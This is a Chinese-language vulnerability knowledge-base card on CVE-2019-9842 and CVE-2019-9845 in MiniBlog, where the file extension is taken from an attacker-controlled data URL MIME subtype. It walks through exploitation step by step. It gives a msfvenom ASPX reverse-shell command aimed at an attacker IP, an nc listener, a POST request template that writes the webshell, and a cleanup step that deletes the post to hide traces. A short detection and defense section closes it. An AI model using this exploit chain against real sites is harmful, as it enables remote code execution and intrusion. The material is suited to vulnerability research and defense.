---
id: web-dotnet-rce-miniblog-data-url-mime-subtype-aspx-file-write
title: MiniBlog 博文 data URL 落盘时扩展名取自 MIME 子类型且无白名单：正文写 data:shell/aspx;base64,<ASPX> 即写出 /posts/files/*.aspx 并执行（CVE-2019-9842；Core 版 data-filename 同理 CVE-2019-9845）
type: scenario
domain: web
path: web/dotnet
technique: miniblog-data-url-mime-subtype-aspx-file-write-rce
tags:
- dotnet
- aspnet-core
- miniblog
- data-url
- file-write
- aspx
- webshell
- rce
- mime-type
- cve-2019-9842
- cve-2019-9845
cve:
- CVE-2019-9842
- CVE-2019-9845
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1347
  verified_at: '2026-12-17T05:46:13+08:00'
  notes: 已对照原文全文与全部 5 张图核对：SaveFilesToDisk 两处正则以 MIME 子类型（src 分支）或 </a> 前文本（href 分支）作扩展名/文件名、ConvertToBytes 后 SaveFileToDisk 落盘并经 src 属性改写触发；图 03 data:shell/aspx 挂载 msfvenom ASPX、图 04 nc 收到反连（iis apppool\.net v4.5、Windows 6.3.9600）、图 05 写出 /posts/files/*.aspx 均一致；CVE-2019-9842（MiniBlog）与 CVE-2019-9845（MiniBlog.Core，img data-filename 属性）与原文时间线一致。原文未给受影响版本区间，未设 affected_versions。小修：卡内「先取日志页 __RequestVerificationToken」笔误改为「登录页」（KB 卡与 staging 草稿同步）。PoC 按原文脚本整理，未实测。
url: /docs/web/dotnet/web-dotnet-rce-miniblog-data-url-mime-subtype-aspx-file-write/
draft: false
kb_aliases:
- CVE-2019-9842
- CVE-2019-9845
- MiniBlog RCE
- MiniBlog.Core data-filename
- SaveFilesToDisk data URL
- data:shell/aspx;base64 aspx
- data URL 落盘扩展名可控
---

## 一句话结论

MiniBlog 的富文本编辑器把图片以 data URL 嵌在博文 `Content` 里，发布时 `SaveFilesToDisk(Post post)` 用正则解析 `data:<type>/<subtype>;base64,...`，把 MIME 的**子类型直接当文件扩展名**、base64 解码后写到 `/posts/files/<guid>.<ext>`，没有任何扩展名白名单；把子类型写成 `aspx`（`data:shell/aspx;base64,<msfvenom 生成的 aspx>`）提交博文，即落盘 `/posts/files/<guid>.aspx`，访问该博文时 `<img src>` 触发 IIS 执行 ASPX，得到 `iis apppool` 身份的 RCE（CVE-2019-9842）。MiniBlog.Core 的同源漏洞改用 `img` 的 `data-filename` 属性直接指定文件名（CVE-2019-9845）。

## 原理

- 编辑器前端把图片内嵌为 data URL 写在 HTML 标记里（原文图 01 的 `<img src="data:image/png;base64,...">`），发布后服务端把 data URL 抽出落盘并把 `src` 改写为 `/posts/files/<guid>.jpeg` 这样的本地路径（图 02）。
- 漏洞代码 `SaveFilesToDisk(Post post)`：
  - 用 `Regex.Matches(post.Content, "(src|href)=\"(data:([^\"]+))\"(>.*?</a>)?")` 扫描每个 data URL；
  - `src` 分支：`extension = Regex.Match(match.Value, "data:([^/]+)/([a-z]+);base64").Groups[2].Value` —— 扩展名 = MIME 子类型（`[a-z]+`）；
  - `href` 分支：`extension = Regex.Match(match.Value, "data:([^/]+)/([a-z0-9+-.]+);base64.*\">(.*)</a>").Groups[3].Value` —— 扩展名/文件名取自 `</a>` 前的链接文本；
  - `byte[] bytes = ConvertToBytes(match.Groups[2].Value)`（base64 解码）→ `Blog.SaveFileToDisk(bytes, extension)` 落盘 → 把 `post.Content` 中的 data URL 替换为 `src="<path>" alt="" `（或 `href="<path>"`）。
- 关键缺陷：扩展名完全来自攻击者可控制的 MIME 子类型，无白名单/黑名单；子类型正则 `[a-z]+` 接受 `aspx`。`ConvertToBytes` 解出的就是攻击者给的任意字节（图 03 的 `data:shell/aspx;base64,PCVB...` 为 msfvenom aspx shell 的 base64）。写出的 `<guid>.aspx` 位于站点目录 `/posts/files/`，IIS 按 ASPX 处理。
- 触发：发布后重定向回博文页，浏览器请求 `<img src="/posts/files/<guid>.aspx">` 即执行 ASPX（图 05 源码中 `src="/posts/files/....aspx"`）；原文 nc 监听随即收到反连（图 04：来自 192.168.194.140，`whoami` = `iis apppool\.net v4.5`，Windows 6.3.9600）。
- MiniBlog.Core：同一功能的实现改为从 `img` 的 `data-filename` 属性取文件名（而不是 MIME 子类型），同样由用户决定扩展名，被分配 CVE-2019-9845。
- 前置：需登录后台作者账号才能发博文；PoC 先取登录页 `__RequestVerificationToken`（表单 token + Cookie）登录 `/views/login.cshtml` 拿 `miniblog` 会话 Cookie，再发 `/post.ashx?mode=save`。

## 触发条件

- 目标运行含该缺陷的 MiniBlog（ASP.NET Core，Windows/IIS 部署）或 MiniBlog.Core；已有可发博文的登录账号。
- 编辑器可切到 markup/HTML 模式，content 原样提交（`/post.ashx?mode=save` 的 `content` 字段）。
- `/posts/files/` 静态目录与 IIS 允许执行 `.aspx`（默认）。

## 利用步骤

1. 登录 MiniBlog 后台，New post，把编辑器切到 markup 模式。
2. 生成 ASPX 载荷：`msfvenom -p windows/x64/shell_reverse_tcp EXITFUNC=thread -f aspx LHOST=<攻击者IP> LPORT=4444 -o shell_no_encoding.aspx`，`base64 -w0 shell_no_encoding.aspx > shell.aspx`；nc 监听 4444。
3. 正文写 `<img src="data:shell/aspx;base64,<base64>" />`（MIME type 任意，subtype=`aspx`）。
4. 发布博客（Save/Publish）。服务端 `SaveFilesToDisk` 写出 `/posts/files/<guid>.aspx`，正文中的 data URL 被替换成该路径。
5. 浏览器加载博文（或 PoC 直接 GET `/posts/files/<guid>.aspx`）触发 ASPX 执行，收到反连 shell（iis apppool 权限）。
6. 脚本化 PoC：登录 → POST `/post.ashx?mode=save`（content 为上述 img data URL）→ 从响应中正则 `/posts/files/(.+?)\.aspx` 拿路径 → GET 触发 → `/post.ashx?mode=delete` 删除临时博文清理痕迹。

## PoC

```bash
# 生成 ASPX 反弹 shell 并 base64
msfvenom -p windows/x64/shell_reverse_tcp EXITFUNC=thread -f aspx LHOST=192.168.194.141 LPORT=4444 -o shell_no_encoding.aspx
base64 -w0 shell_no_encoding.aspx > shell.aspx

# 博文正文（markup 模式下提交的 content）
# <img src="data:shell/aspx;base64,<shell.aspx 的 base64>" />
```

```text
POST /post.ashx?mode=save
Content-Type: application/x-www-form-urlencoded

id=<random>&isPublished=True&title=<random>&excerpt=&categories=&content=<urlencoded img data URL>&__RequestVerificationToken=<token>
Cookie: __RequestVerificationToken=<cookie>; miniblog=<session>
```

期望：落盘 `/posts/files/<guid>.aspx`；访问该博文页面即触发，nc 收到 `Microsoft Windows [Version 6.3.9600]` 与会话（`whoami` → `iis apppool\.net v4.5`）。

## 变体与关联

- MiniBlog.Core 变体（CVE-2019-9845）：`img` 的 `data-filename` 属性直接给出文件名/扩展名（原文未展开细节）。
- `href` 分支：扩展名/文件名取自链接文本 `(.*)</a>`，同为攻击者可控，可写任意名称的文件。
- 通用模式：把"内容内嵌 base64 文件"在保存时抽出落盘的功能，若扩展名/文件名来自输入（MIME 子类型、data-filename、链接文本）且无白名单，就等价于任意扩展名任意内容文件写入 → webshell。同目录任意文件写入类卡：`web-dotnet-ashx-upload-query-filename-path-arbitrary-write`、`web-dotnet-jhsoft-editmain-arbitrary-file-write`、`web-dotnet-smarterstats-grpc-serviceoperations-arbitrary-file-read-write-webshell-rce`。

## 检测与防御

- 升级到修复版本（两个 GitHub 项目在 2019-03-16 已发补丁）。
- 落盘扩展名/文件名由服务端白名单决定（仅图片扩展名 + 服务端生成随机名，扩展名不取自输入）；`/posts/files/` 目录禁止脚本执行（IIS 移除或禁用 aspx handler）。
- 检测：博文 `content` 中出现 `data:` 且 MIME 子类型为 `aspx`/`ashx`/`asp`/`cshtml` 等脚本后缀；`/posts/files/` 下出现非图片扩展名文件；w3wp 派生 cmd/powershell。
